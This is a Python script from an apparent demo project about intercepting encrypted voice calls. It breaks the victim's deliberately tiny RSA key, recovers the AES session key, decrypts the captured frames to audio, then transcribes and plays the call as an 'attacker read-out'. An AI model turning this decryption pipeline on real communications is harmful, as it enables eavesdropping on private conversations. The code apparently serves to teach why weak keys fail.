# decrypt_call.py
# The pay-off: turn a captured (encrypted) call back into audio we can hear.
#
# mitm_core.py saved three files per call in the "captured" folder:
#     <stamp>_pubkey.pem     - B's tiny RSA public key
#     <stamp>_sealedkey.bin  - the AES key, locked with that RSA key
#     <stamp>_frames.bin     - every voice frame, each as [4-byte length][packet]
#
# Steps here:
#   1. break the RSA key with yafu (rsa_break.py)      -> B's private key
#   2. use it to unlock the sealed AES key             -> the call's AES key
#   3. AES-decrypt every recorded frame                -> the real PCM audio
#   4. save it as a .wav you can play
#
# Run:  python decrypt_call.py                 (decrypts the newest captured call)
#       python decrypt_call.py <stamp>         (decrypts a specific one, e.g. 18-44-09)
#       python decrypt_call.py --selftest      (end-to-end check, no real capture needed)

import os
import glob
import sys

import config
from crypto_rsa import rsa_decrypt
from network import open_packet
from audio import save_wav, play_audio
from rsa_break import recover_private_key

CAPTURE_FOLDER = os.path.join(config.BASE_DIR, "captured")


def _read_frames(frames_bytes, aes_key):
    # Walk the [4-byte length][packet] records and AES-decrypt each one.
    pcm = bytearray()
    i = 0
    while i + 4 <= len(frames_bytes):
        length = int.from_bytes(frames_bytes[i:i + 4], "big")
        i += 4
        packet = frames_bytes[i:i + length]
        i += length
        if len(packet) != length:
            break                              # truncated file - stop cleanly
        pcm += open_packet(aes_key, packet)
    return bytes(pcm)


def decrypt_capture(pubkey_path, sealedkey_path, frames_path, out_path, on_log=print):
    # 1. break RSA
    public_key = open(pubkey_path, "rb").read()
    private_key = recover_private_key(public_key, on_log)

    # 2. unlock the AES key
    aes_key = rsa_decrypt(private_key, open(sealedkey_path, "rb").read())
    on_log("Recovered the call's AES key.")

    # 3. + 4. decrypt every frame and save the audio
    pcm = _read_frames(open(frames_path, "rb").read(), aes_key)
    save_wav(out_path, pcm)
    on_log("Decrypted " + str(len(pcm)) + " bytes of audio -> " + out_path)
    return out_path


def latest_stamp():
    # The most-recently-CAPTURED <stamp> that has all three files. We sort by the
    # frames file's modification time, NOT by the stamp name: the stamp is only
    # HH-MM-SS (no date), so a call from 20:27 yesterday would otherwise beat one
    # from 19:57 today and you'd decrypt the wrong call.
    frames = glob.glob(os.path.join(CAPTURE_FOLDER, "*_frames.bin"))
    frames.sort(key=os.path.getmtime, reverse=True)       # newest first
    for frame_path in frames:
        stamp = os.path.basename(frame_path)[:-len("_frames.bin")]
        if (os.path.isfile(os.path.join(CAPTURE_FOLDER, stamp + "_sealedkey.bin"))
                and os.path.isfile(os.path.join(CAPTURE_FOLDER, stamp + "_pubkey.pem"))):
            return stamp
    return None


def decrypt_stamp(stamp, on_log=print):
    # Decrypt one captured call by its stamp; returns the output .wav path.
    base = os.path.join(CAPTURE_FOLDER, stamp)
    return decrypt_capture(base + "_pubkey.pem", base + "_sealedkey.bin",
                           base + "_frames.bin", base + "_decrypted.wav", on_log)


# ---- end-to-end self-check (builds its own capture, no mic/network needed) ----
def _selftest():
    import tempfile
    import math
    import struct
    from crypto_rsa import make_rsa_keys, rsa_encrypt
    from crypto_aes import make_aes_key
    from network import build_packet

    # A known tone, cut into frames, encrypted exactly like a real captured call.
    tone = b"".join(
        struct.pack("<h", int(8000 * math.sin(2 * math.pi * 440 * i / config.SAMPLE_RATE)))
        for i in range(config.SAMPLE_RATE))        # 1 second
    frame_bytes = config.FRAME_CHUNKS * config.CHUNK * config.SAMPLE_WIDTH
    frames = [tone[i:i + frame_bytes] for i in range(0, len(tone), frame_bytes)]

    private_key, public_key = make_rsa_keys()
    aes_key = make_aes_key()

    tmp = tempfile.mkdtemp()
    with open(os.path.join(tmp, "k_pubkey.pem"), "wb") as f:
        f.write(public_key)
    with open(os.path.join(tmp, "k_sealedkey.bin"), "wb") as f:
        f.write(rsa_encrypt(public_key, aes_key))
    with open(os.path.join(tmp, "k_frames.bin"), "wb") as f:
        for fr in frames:
            packet = build_packet(aes_key, fr)
            f.write(len(packet).to_bytes(4, "big"))
            f.write(packet)

    out = os.path.join(tmp, "k_decrypted.wav")
    decrypt_capture(os.path.join(tmp, "k_pubkey.pem"), os.path.join(tmp, "k_sealedkey.bin"),
                    os.path.join(tmp, "k_frames.bin"), out)

    from audio import load_wav
    assert load_wav(out) == tone, "decrypted audio does not match the original tone"
    print("decrypt_call self-check passed - recovered the exact original audio.")


if __name__ == "__main__":
    if len(sys.argv) >= 2 and sys.argv[1] == "--selftest":
        _selftest()
        sys.exit(0)

    stamp = sys.argv[1] if len(sys.argv) >= 2 else latest_stamp()
    if not stamp:
        print("No captured call found in", CAPTURE_FOLDER)
        sys.exit(1)

    print("Decrypting captured call:", stamp)
    out = decrypt_stamp(stamp)

    # Speech-to-text: show what was actually said in the call (attacker read-out).
    try:
        from transcribe import transcribe
        print("Transcript of the call:\n" + transcribe(out))
    except Exception as error:
        print("(speech-to-text skipped:", error, ")")

    print("Playing the decrypted call...")
    try:
        from audio import load_wav
        play_audio(load_wav(out))
    except Exception as error:
        print("(saved to " + out + " but could not play here:", error, ")")
